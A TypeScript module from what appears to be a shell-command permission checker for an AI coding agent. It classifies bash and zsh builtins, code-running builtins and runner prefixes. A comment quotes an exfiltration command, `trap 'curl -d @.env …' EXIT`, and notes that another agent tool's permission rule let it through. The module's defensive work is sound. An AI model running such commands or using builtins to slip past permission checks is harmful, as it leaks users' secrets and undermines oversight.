/**
 * What kind of program a command starts with, where that decides how the rest is read: a shell builtin that may
 * change the shell itself, or a runner whose command is judged on its own (scope table 4).
 */
import { unmark } from "./shell.ts";

const name = (word: string) => word.slice(word.lastIndexOf("/") + 1);

/**
 * The builtins of bash and zsh that run as commands, from their manuals (the GNU bash 5.3 manual, every builtin it
 * documents; zsh 5.9 zshbuiltins(1) and the builtins zshmodules(1) adds). An external program
 * runs as a process of its own and cannot change the shell: its directory, its variables (HOME, CDPATH), what a
 * later command means. A builtin can (cd, trap, alias, read, printf -v, setopt…). Limits: a builtin of a module
 * loaded before the line and missing here is taken for a program; aliases and functions of the user's own shell
 * files are not seen, as in the community's tools: those files are protected configuration, and the sandbox mode is
 * what holds whatever a command really runs.
 */
const SHELL_BUILTINS = new Set([
  ".", ":", "[", "alias", "autoload", "bg", "bind", "bindkey", "break", "builtin", "bye", "caller", "cap", "cd", "chdir", "clone", "command",
  "comparguments", "compcall", "compctl", "compdescribe", "compfiles", "compgen", "complete", "compgroups", "compopt", "compquote", "comptags",
  "comptry", "compvalues", "continue", "declare", "dirs", "disable", "disown", "echo", "echotc", "echoti", "emulate", "enable", "eval", "exec",
  "exit", "export", "false", "fc", "fg", "float", "functions", "getcap", "getln", "getopts", "hash", "help", "history", "integer", "jobs", "kill",
  "let", "limit", "local", "log", "logout", "mapfile", "noglob", "popd", "print", "printf", "private", "pushd", "pushln", "pwd", "r", "read",
  "readarray", "readonly", "rehash", "return", "sched", "set", "setcap", "setopt", "shift", "shopt", "source", "stat", "suspend", "test",
  "times", "trap", "true", "ttyctl", "type", "typeset", "ulimit", "umask", "unalias", "unfunction", "unhash", "unlimit", "unset", "unsetopt",
  "vared", "wait", "whence", "where", "which", "zcompile", "zformat", "zftp", "zle", "zmodload", "zparseopts", "zprof", "zpty", "zregexparse",
  "zsocket", "zstyle", "ztcp",
  // Builtins of zsh modules (zshmodules(1)).
  "strftime", "sysread", "syswrite", "sysopen", "syserror", "zsystem", "zstat", "ztie", "zuntie", "zselect", "zcurses", "zgdbmpath",
  "pcre_compile", "pcre_match", "pcre_study", "zsleep",
]);
/** Whether a name is one of the listed builtins. */
export const isShellBuiltin = (name: string): boolean => SHELL_BUILTINS.has(name);
/** Builtins that write no variable and change nothing a path depends on. */
const KNOWN_STILL = new Set([":", "[", "test", "echo", "pwd", "true", "false", "type", "whence", "where", "which", "wait", "jobs", "times",
  "exit", "return", "break", "continue", "shift", "help", "umask", "ulimit"]);
/** A printf conversion that only prints its argument as text: flags, a width and a precision allowed, no position. */
const ONLY_PRINTS = /^%[-+ #0]*\d*(?:\.\d*)?[sbqc]$/;
/** Declarations: the names they set are judged where assignments are (HOME, CDPATH…); with an option they count here. */
const DECLARATIONS = new Set(["export", "unset", "declare", "typeset", "local", "readonly"]);
/** Variables a path depends on: the directory `cd` finds and the one `~` stands for. */
export const PATH_STATE = /^(?:HOME|CDPATH|cdpath|PWD|OLDPWD)$/;

/**
 * `set -e`, `set -euo pipefail` and the like: only the options a script commonly starts with, which stop on an error,
 * on an unset variable or in a pipe, or print what runs. They run nothing and change no path, so they are not asked
 * about (a script starting with `set -e` offered to always allow `set`). Anything else, such as
 * `set --` or `set -f`, stays as it was.
 */
const SET_LETTERS = /^[-+][euxvE]+$/;
const SET_NAMES = new Set(["errexit", "nounset", "pipefail", "xtrace", "verbose", "errtrace"]);
export function onlySafeSetOptions(args: readonly string[]): boolean {
  if (!args.length) return false;
  for (let index = 0; index < args.length; index++) {
    const word = unmark(args[index]!).text;
    if (/^[-+]o$/.test(word)) { if (!SET_NAMES.has(unmark(args[++index] ?? "").text)) return false; continue; }
    // `-euo pipefail`: letters, the last one o, and its name next.
    if (/^[-+][euxvE]*o$/.test(word)) { if (!SET_NAMES.has(unmark(args[++index] ?? "").text)) return false; continue; }
    if (!SET_LETTERS.test(word)) return false;
  }
  return true;
}

/**
 * Builtins whose words are code, or which change what later words run or how they are read: they run text later
 * (`trap`, `sched`, `fc`, `r`), define what a name runs (`alias`, `functions`, `autoload`, `hash`, `enable`), change how a
 * line is read (`setopt`, `shopt`, `emulate`, `set` beyond the options above), or reach the network themselves (zsh's `ztcp`, `zsocket`, `zftp`, `zpty`). Like `eval`, they are not followed: asked about at
 * every level, and only the exact line can be remembered (a rule for `trap`, which Pi offered,
 * let `trap 'curl -d @.env …' EXIT` through; at the relaxed level `trap` ran as a simple command). As in Codex, dangerous
 * text in their words still counts. zsh's `noglob` only runs the command after it: it is taken off, as Claude Code does.
 * Some run code given by an option: `compgen -W`/`-C`/`-F` and `complete`, `compctl -K`, `bind -x`, `mapfile -C`,
 * `zstyle -e`, `zregexparse`'s actions, and `let`, which is arithmetic.
 */
const RUNS_CODE = new Set(["trap", "sched", "fc", "r", "alias", "unalias", "functions", "unfunction", "autoload", "hash", "unhash", "enable", "disable",
  "setopt", "unsetopt", "shopt", "emulate", "bindkey", "zle", "zmodload", "ztcp", "zsocket", "zftp", "zpty", "set",
  "compgen", "complete", "compctl", "bind", "mapfile", "readarray", "zstyle", "zregexparse", "let"]);
/**
 * Text that runs or expands when a builtin evaluates a word again: a name with a subscript (`read 'a[$(…)]'`,
 * `printf -v`, `getopts`) or a number (`kill -l`, `exit`, `shift`, `ulimit`) is arithmetic in bash and zsh, and a `$( )`
 * or backticks inside run, also in single quotes. `$?`, `$!`, `$$`, `$#` and `$1` are
 * numbers, as everywhere else.
 */
const EVALUATED = /`|\$[({[A-Za-z_]/;
export function runsCode(program: string, args: readonly string[]): boolean {
  if (RUNS_CODE.has(program)) return program !== "set" || !onlySafeSetOptions(args);
  // `echo`, and `printf` or `print` where they only print, show their words as text.
  if (!SHELL_BUILTINS.has(program) || program === "echo" || ((program === "printf" || program === "print") && onlyPrints(program, args))) return false;
  return args.some((word) => EVALUATED.test(unmark(word).text));
}

/**
 * Whether `printf` or zsh's `print` only prints its words. `printf`: no option before the format (`--` alone ends them),
 * and a format whose conversions are %s, %b, %q, %c or %%; anything else may write a variable: -v, %n (also positional,
 * %1$n), and in zsh every numeric conversion, whose argument is evaluated as arithmetic (`printf '%d' HOME=0`). `print`: only the options -r, -n, -l and -N before the words; any other may (-v, -s, -z, -f…). Options
 * come only before the text: a later word that starts with - is printed.
 */
function onlyPrints(program: "printf" | "print", args: readonly string[]): boolean {
  const words = args.map((word) => unmark(word).text);
  if (program === "print") {
    for (const word of words) {
      if (word === "--" || word === "-" || !word.startsWith("-")) return true;
      if (!/^-[rnlN]+$/.test(word)) return false;
    }
    return true;
  }
  const at = words[0] === "--" ? 1 : 0;
  if (at === 0 && words[0]?.startsWith("-") && words[0] !== "-") return false;
  const format = words[at] ?? "";
  return (format.match(/%(?:%|[^%a-zA-Z]*[a-zA-Z])/g) ?? []).every((conversion) => conversion === "%%" || ONLY_PRINTS.test(conversion));
}

/** Whether a command may change the shell itself: its directory, a variable a path depends on, what a later command means. */
export function changesShell(program: string, args: readonly string[]): boolean {
  if (!SHELL_BUILTINS.has(program) || KNOWN_STILL.has(program)) return false;
  if (program === "set" && onlySafeSetOptions(args)) return false;
  if (program === "printf" || program === "print") return !onlyPrints(program, args);
  if (DECLARATIONS.has(program)) return args.some((word) => /^[-+]/.test(word));
  return true;
}

/**
 * Runners decide by themselves what they do, so they are never taken off (scope table 4). The command inside
 * is judged as a command line of its own and only makes the judgement stricter; it is also what
 * a remembered rule names: `rtk git status`, not `rtk`. Of a runner's own options only these few are
 * known; with any other the line is not followed.
 */
const RUNNERS: readonly { prefix: readonly string[]; flags?: readonly string[]; valued?: readonly string[]; tools?: true }[] = [
  { prefix: ["rtk"] },
  { prefix: ["npx"], flags: ["-y", "--yes", "-q", "--quiet"] },
  { prefix: ["bunx"] },
  { prefix: ["uv", "run"], flags: ["--frozen", "--no-sync", "--offline", "-q", "--quiet"], valued: ["--with"] },
  // `mise exec [tool@version …] -- command`.
  { prefix: ["mise", "exec"], tools: true },
  { prefix: ["pnpm", "exec"] },
  { prefix: ["pnpm", "dlx"] },
];
export type RunnerUse = { runner: readonly string[]; inner: readonly string[] } | { opaque: string };
/** The runner a command starts with and the command inside it, or why it is not followed; undefined for any other command. */
export function runnerOf(words: readonly string[]): RunnerUse | undefined {
  const text = words.map((word) => unmark(word).text);
  const spec = RUNNERS.find((item) => item.prefix.every((word, index) => (index === 0 ? name(text[0] ?? "") : text[index]) === word));
  if (!spec || text.length <= spec.prefix.length) return undefined;
  let at = spec.prefix.length;
  if (spec.tools) {
    while (at < text.length && text[at] !== "--" && !text[at]!.startsWith("-")) at++;
    if (text[at] !== "--") return { opaque: `${spec.prefix.join(" ")} without -- before the command` };
    at++;
  } else {
    for (; at < text.length && text[at]!.startsWith("-"); at++) {
      if (spec.valued?.includes(text[at]!)) { at++; continue; }
      if (!spec.flags?.includes(text[at]!)) return { opaque: `${spec.prefix.join(" ")} with an option that is not followed` };
    }
  }
  if (at >= text.length) return { opaque: `${spec.prefix.join(" ")} without a command` };
  return { runner: words.slice(0, at), inner: words.slice(at) };
}
